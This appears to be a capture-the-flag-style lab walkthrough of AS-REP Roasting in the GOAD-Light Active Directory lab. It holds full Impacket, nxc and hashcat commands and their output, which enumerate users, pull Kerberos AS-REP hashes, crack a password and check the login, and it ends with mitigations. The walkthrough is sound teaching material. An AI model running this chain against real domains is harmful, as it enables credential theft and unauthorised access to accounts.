### AS-REP Roasting

# Environment : GOAD-Light

# Theory

The AS-REP Roasting attack targets the accounts with the Do Not Require Kerberos preauthentication setting enable. That allows an attacker to obtain encrypted material to try to crack it offline.

With the accounts that do have pre-authentication enabled (by default, the setting is enable), the user must prove that it knows the password to get a TGT. It encrypts the timestamp using the user's password. Generally, an attacker that do not know the password will not be able to encrypt correctly the timestamp.
With the accounts that have pre-authentication disabled, the user don't need to prove it knows the password. The timestamp is not required and the DC can issue a TGT (encrypted with the KRBTGT hash) and a session key (encrypted with the user's password).

We then make offline cracking, in order to retrieve the user's password, comparing to the session key.

# Technique

Let's start by enumerating the network, as usual

```bash
└─$ nxc smb 192.168.56.0/24
SMB         192.168.56.22   445    CASTELBLACK      [*] Windows 10 / Server 2019 Build 17763 x64 (name:CASTELBLACK) (domain:north.sevenkingdoms.local) (signing:False) (SMBv1:None)
SMB         192.168.56.10   445    KINGSLANDING     [*] Windows 10 / Server 2019 Build 17763 x64 (name:KINGSLANDING) (domain:sevenkingdoms.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         192.168.56.11   445    WINTERFELL       [*] Windows 10 / Server 2019 Build 17763 x64 (name:WINTERFELL) (domain:north.sevenkingdoms.local) (signing:True) (SMBv1:None) (Null Auth:True)
Running nxc against 256 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

Let's enumerate users account with Kerberos pre-authentication setting disabled. We cannot list these accounts without having a list of users. So we'll use Impacket's suite to enumerate accounts in the domain, but it requires to know the pasword of the provided user.

```bash
└─$ GetADUsers.py -all -dc-ip 192.168.56.11 north.sevenkingdoms.local/robb.stark    
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

Password:
[*] Querying 192.168.56.11 for information about domain.
Name                  Email                           PasswordLastSet      LastLogon           
--------------------  ------------------------------  -------------------  -------------------
Administrator                                         2026-11-30 11:46:22.053392  2026-11-30 14:14:24.163426 
Guest                                                 <never>              <never>             
vagrant                                               2021-05-12 04:38:55.922520  2026-11-30 14:21:33.678924 
krbtgt                                                2026-11-30 11:50:19.302239  <never>             
                                                      2026-11-30 12:00:19.381865  <never>             
arya.stark                                            2026-11-30 12:22:03.516419  <never>             
eddard.stark                                          2026-11-30 12:22:06.346751  2026-12-10 01:40:54.712550 
catelyn.stark                                         2026-11-30 12:22:08.828776  <never>             
robb.stark                                            2026-11-30 12:22:11.265925  2026-12-10 01:45:04.923698 
sansa.stark                                           2026-11-30 12:22:13.785652  <never>             
brandon.stark                                         2026-11-30 12:22:16.376210  2026-12-08 05:05:32.371596 
rickon.stark                                          2026-11-30 12:22:18.906898  <never>             
hodor                                                 2026-11-30 12:22:21.487938  <never>             
jon.snow                                              2026-11-30 12:22:24.047360  <never>             
samwell.tarly                                         2026-11-30 12:22:26.672523  <never>             
jeor.mormont                                          2026-11-30 12:22:28.891029  <never>             
sql_svc                                               2026-11-30 12:22:31.171185  2026-12-10 01:13:19.802608 
```

The next step is to put all the usernames into a file, for me AccountsList.txt, to then use it to get the hashes eventually of accounts with pre authentication disabled
```bash
└─$ GetNPUsers.py north.sevenkingdoms.local/ -dc-ip 192.168.56.11 -no-pass -usersfile AccountsList.txt -format hashcat -outputfile ASREPhashes.txt
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] User vagrant doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] User arya.stark doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User eddard.stark doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User catelyn.stark doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User robb.stark doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User sansa.stark doesn't have UF_DONT_REQUIRE_PREAUTH set
$krb5asrep$23$brandon.stark@NORTH.SEVENKINGDOMS.LOCAL:52de1007a1bd1[...]
[-] User rickon.stark doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User hodor doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User jon.snow doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User samwell.tarly doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User jeor.mormont doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User sql_svc doesn't have UF_DONT_REQUIRE_PREAUTH set
```

We got the hash for the account brandon.stark. Let's crack it using hashcat :

```bash
└─$ hashcat -m 18200 -a 0 ASREPhashes.txt /usr/share/wordlists/rockyou.txt --force 
hashcat (v7.1.2) starting

[...]

$krb5asrep$23$brandon.stark@NORTH.SEVENKINGDOMS.LOCAL:52de1007a1bd[...]:[PASSWORD CRACKED]
                                                          
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 18200 (Kerberos 5, etype 23, AS-REP)
Hash.Target......: $krb5asrep$23$brandon.stark@NORTH.SEVENKINGDOMS.LOC...1eeebe
Time.Started.....: Thu Dec 10 02:02:04 2026, (0 secs)
Time.Estimated...: Thu Dec 10 02:02:04 2026, (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:  3750.1 kH/s (2.02ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 65536/14344385 (0.46%)
Rejected.........: 0/65536 (0.00%)
Restore.Point....: 49152/14344385 (0.34%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: truckin -> sabrina7
Hardware.Mon.#01.: Temp: 66c Util: 11%

Started: Thu Dec 10 02:02:03 2026
Stopped: Thu Dec 10 02:02:06 2026
```

We obtained a password, because it was weak. We can try to connect using netcat in order to verify.  

```bash
└─$ nxc smb 192.168.56.11 -u'brandon.stark' -p'iseedeadpeople'
SMB         192.168.56.11   445    WINTERFELL       [*] Windows 10 / Server 2019 Build 17763 x64 (name:WINTERFELL) (domain:north.sevenkingdoms.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         192.168.56.11   445    WINTERFELL       [+] north.sevenkingdoms.local\brandon.stark:iseedeadpeople 
```

It means, we sucessfully succeeded into making an AS-REP Roasting attack. 

# Mitigations 

- Require Kerberos pre-authentication
- Use strong and unique password
- Apply least privileges policy
- Use a strong kerberos encryption
